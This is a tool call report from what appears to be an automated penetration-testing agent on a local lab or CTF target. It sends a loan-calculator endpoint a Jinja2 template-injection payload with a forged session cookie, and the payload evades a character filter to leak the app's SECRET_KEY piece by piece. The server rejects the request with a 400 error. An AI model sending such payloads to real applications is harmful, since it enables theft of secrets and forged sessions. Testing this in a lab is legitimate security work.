# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: secret_key_test_yoursecret_pat
- **Call ID**: 3JDHy11TShEZ6Q2FAvh0GLFOstA

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'yoursecret'%}{%print(1)%}{%endif%}{%if 'rs' in v%}{%print(2)%}{%endif%}{%if 'ty' in v%}{%print(3)%}{%endif%}{%if '_' in v%}{%print(4)%}{%endif%}{%if 'yo' in v%}{%print(5)%}{%endif%}{%if 'et' in v%}{%print(6)%}{%endif%}{%if 'our' in v%}{%print(7)%}{%endif%}{%if 'se' in v%}{%print(8)%}{%endif%}{%if 're' in v%}{%print(9)%}{%endif%}{%if 'cr' in v%}{%print(0)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1162 bytes):
GET /total_loan_payments?principal=%7B%25set+k%3D%27SECRET%27+~+%28%27%25c%27+%25+95%29+~+%27KEY%27%25%7D%7B%25set+v+%3D+%28%27%25%28%27+~+k+~+%27%29s%27%29+%25+config%25%7D%7B%25if+v+%3D%3D+%27yoursecret%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27rs%27+in+v%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27ty%27+in+v%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%27_%27+in+v%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27yo%27+in+v%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%27et%27+in+v%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%27our%27+in+v%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%27se%27+in+v%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+%27re%27+in+v%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25if+%27cr%27+in+v%25%7D%7B%25print%280%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 184ns, connect: 705.982µs, server: 4.342866ms, total: 6.005105ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-702023099.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:56:09 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
